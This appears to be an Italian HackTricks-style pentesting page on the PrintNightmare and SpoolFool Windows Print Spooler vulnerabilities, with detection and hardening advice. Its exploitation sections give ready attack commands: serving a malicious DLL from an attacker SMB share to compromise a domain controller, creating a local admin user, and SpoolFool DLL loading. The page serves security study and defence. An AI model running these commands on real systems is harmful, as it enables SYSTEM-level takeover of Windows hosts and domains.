# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE nello spooler di stampa di Windows)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare è il nome collettivo dato a una famiglia di vulnerabilità nel servizio Windows **Print Spooler** che consentono l'**esecuzione di codice arbitrario come SYSTEM** e, quando lo spooler è raggiungibile tramite RPC, **l'esecuzione remota di codice (RCE) sui controller di dominio e sui file server**. Le CVE maggiormente sfruttate sono **CVE-2021-1675** (inizialmente classificata come LPE) e **CVE-2021-34527** (RCE completa). Vulnerabilità successive, come **CVE-2021-34481 (“Point & Print”)** e **CVE-2022-21999 (“SpoolFool”)** , dimostrano che la superficie di attacco è ancora ben lontana dall'essere stata completamente eliminata.

Se cerchi la **forzatura dell'autenticazione / relay** tramite lo spooler anziché la **RCE/LPE basata sui driver**, consulta [quest'altra pagina sull'abuso della coercizione della stampante](printers-spooler-service-abuse.md). Questa pagina si concentra sul **caricamento di driver / DLL come SYSTEM**.

Per la distinta **vulnerabilità di heap overflow nell’enumerazione dei moduli** e per il relativo limite di raggiungibilità in-process, che richiede privilegi di amministratore e `SeDebugPrivilege`, consulta [lunghezze di output dichiarate dal chiamante e stringhe impacchettate all’indietro](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Componenti vulnerabili e CVE

| Anno | CVE | Nome breve | Primitiva | Note |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“Incubo della stampa #1”|LPE|Corretta nell'aggiornamento cumulativo di giugno 2021, ma aggirata da CVE-2021-34527|
|2021|CVE-2021-34527|“Incubo della stampa”|RCE/LPE|`AddPrinterDriverEx` consente agli utenti autenticati di caricare un driver DLL da una condivisione remota; dopo agosto 2021, di solito ciò richiede criteri Point & Print indeboliti|
|2021|CVE-2021-34481|“Punta e stampa”|LPE|Installazione di driver non firmati da parte di utenti non amministratori|
|2022|CVE-2022-21999|“SpoolFool”|LPE|Creazione arbitraria di directory → DLL planting – funziona dopo le patch del 2021|

Tutti sfruttano uno dei **metodi RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) oppure si affidano alle relazioni di attendibilità all'interno di **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Tecniche di sfruttamento

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Compromissione remota di un controller di dominio (CVE-2021-34527)

Un utente di dominio autenticato ma **senza privilegi** può eseguire DLL arbitrarie come **NT AUTHORITY\SYSTEM** su uno spooler remoto (spesso il controller di dominio) tramite:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Tra i PoC più diffusi figurano **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) e i moduli `misc::printnightmare / lsa::addsid` di Benjamin Delpy in **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Escalation dei privilegi locale (qualsiasi versione di Windows supportata, 2021-2024)

La stessa API può essere chiamata **localmente** per caricare un driver da `C:\Windows\System32\spool\drivers\x64\3\` e ottenere i privilegi SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Analisi moderna sui sistemi aggiornati

Su un sistema completamente aggiornato, i PoC pubblici di PrintNightmare spesso non funzionano perché ora Windows limita per impostazione predefinita l'installazione dei driver di stampa ai **soli amministratori** (`RestrictDriverInstallationToAdministrators=1` dal 10 agosto 2021). Prima di lanciare un exploit contro un obiettivo, verifica se nell'ambiente questa modifica di sicurezza è stata annullata per le distribuzioni di stampanti legacy:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Di solito, i due valori deboli più interessanti sono:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Da Linux, verifica rapidamente che l'obiettivo esponga le interfacce RPC di stampa pertinenti prima di eseguire un PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Alcuni strumenti pubblici più recenti offrono anche un flusso di lavoro più sicuro per **controllare/elencare** prima di inviare una DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Se un utente con privilegi ridotti riceve `RPC_E_ACCESS_DENIED` (`0x8001011b`), di solito si tratta del comportamento predefinito introdotto dopo il 2021, non di un errore di trasporto.

> Su Windows 11 22H2 e versioni successive e sulle build client più recenti, per impostazione predefinita la stampa remota usa **RPC su TCP** e **RPC su named pipe** (`\PIPE\spoolss`) è disabilitato, a meno che non venga riabilitato esplicitamente. Alcuni PoC meno recenti e appunti di laboratorio presuppongono ancora che la named pipe sia raggiungibile.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Abuso di Package Point & Print nelle reti «aggiornate»

Molti ambienti aziendali sono rimasti **vulnerabili a causa delle policy** anche dopo le patch originali del 2021, perché i flussi di lavoro dell'help desk o dei server di stampa richiedevano ancora agli utenti non amministratori di installare o aggiornare i driver. In pratica, il playbook offensivo diventa:

- Se le richieste di sicurezza sono completamente disabilitate, il **PrintNightmare classico basato su DLL arbitrarie** resta la via più breve.
- Se è abilitata l'opzione `Only use Package Point and Print`, di solito occorre passare a un percorso basato su un **driver firmato compatibile con i pacchetti** , anziché depositare una DLL grezza.<sup>[[3]](#references)</sup>
- Le ricerche del 2024 hanno dimostrato che **`Package Point and Print - Approved servers` non costituisce di per sé un confine di attendibilità invalicabile**: se un aggressore riesce a falsificare o dirottare la risoluzione dei nomi di un server di stampa approvato, le vittime possono comunque essere reindirizzate a un server dannoso che soddisfa i controlli delle policy.<sup>[[4]](#references)</sup>
- Anche combinare il rafforzamento UNC con RPC-over-SMB forzato può rivelarsi inaffidabile, perché i client moderni possono **ripiegare su RPC su TCP**.<sup>[[4]](#references)</sup>

Ecco perché lo sfruttamento moderno di vulnerabilità in stile PrintNightmare consiste spesso più nell’**abusare dei criteri di distribuzione delle stampanti aziendali** che nel ripetere senza modifiche il PoC originale del 2021.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – aggirare le correzioni del 2021

Le patch Microsoft del 2021 hanno bloccato il caricamento remoto dei driver, ma **non hanno rafforzato le autorizzazioni delle directory**. SpoolFool abusa del parametro `SpoolDirectory` per creare una directory arbitraria in `C:\Windows\System32\spool\drivers\`, vi deposita una DLL payload e forza lo spooler a caricarla:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> L’exploit funziona su Windows 7 → Windows 11 e Server 2012R2 → 2022 completamente aggiornati, prima degli aggiornamenti di febbraio 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Rilevamento e ricerca delle minacce

* **Log PrintService** – abilitare il canale *Microsoft-Windows-PrintService/Operational* e monitorare **l’ID evento 316** (driver aggiunto/aggiornato, di solito include i nomi delle DLL) sia nei tentativi riusciti che in quelli non riusciti. Affiancarlo a **gli ID evento 808/811** per rilevare errori sospetti nel caricamento di moduli/driver dello spooler.
* **Sysmon** – `Event ID 7` (Immagine caricata) o `11/23` (Scrittura/eliminazione file) in `C:\Windows\System32\spool\drivers\*` quando il processo padre è **spoolsv.exe**.
* **Discendenza dei processi** – generare un avviso ogni volta che **spoolsv.exe** avvia `cmd.exe`, `rundll32.exe`, PowerShell o qualsiasi processo figlio non firmato e inatteso.
* **Telemetria di rete** – i recuperi SMB inattesi da `spoolsv.exe` verso condivisioni controllate da un aggressore o il traffico RPC della stampante insolito proveniente da server che non dovrebbero fungere da server di stampa sono entrambi indicatori di grande rilevanza.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Mitigazione e rafforzamento della sicurezza

1. **Applicare le patch!** – installare l’ultimo aggiornamento cumulativo su ogni host Windows in cui è installato il servizio Print Spooler.
2. **Disabilitare lo spooler dove non è necessario**, soprattutto nei controller di dominio:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Bloccare le connessioni remote** consentendo comunque la stampa locale – Criteri di gruppo: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Mantenere Point & Print riservato agli amministratori** impostando:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Indicazioni dettagliate nella KB5005652 di Microsoft<sup>[[1]](#references)</sup>
5. Se i requisiti aziendali impongono `RestrictDriverInstallationToAdministrators=0`, considerare qualsiasi altro criterio delle stampanti soltanto una **mitigazione parziale**. Come minimo, preferire i **driver compatibili con i pacchetti**, abilitare **Usa solo Point and Print con pacchetti** e limitare **Point and Print con pacchetti - Server approvati** ai server di stampa esplicitamente autorizzati all’interno della foresta.<sup>[[3]](#references)</sup>
6. **Non ripristinare la privacy RPC delle stampanti** solo per correggere le mappature delle stampanti non funzionanti. Gli ambienti che impostano `RpcAuthnLevelPrivacyEnabled=0` annullano il rafforzamento introdotto per **CVE-2021-1678** e in genere meritano un esame più approfondito durante un’attività di sicurezza.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Ricerche e strumenti correlati

* Moduli [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – implementazione standard di Impacket con le modalità `-check`, `-list` e `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – wrapper con distribuzione SMB integrata, supporto per più target e modalità `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – abuso di driver di stampa vulnerabili forniti dall’utente tramite Point & Print con pacchetti
* Exploit e write-up di SpoolFool
* Micro-aggiornamenti di 0patch per SpoolFool e altri bug dello spooler

Se vuoi **forzare l’autenticazione** tramite lo spooler invece di caricare un driver, vai a [Abuso del servizio spooler di stampa](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Microsoft – KB5005652: Gestire il nuovo comportamento predefinito di installazione dei driver Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – Lo sciocco dello spool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Guida pratica a PrintNightmare nel 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare non è ancora finito](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Sfruttare il reverse engineering ER 11 (PDF della ricerca completa)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
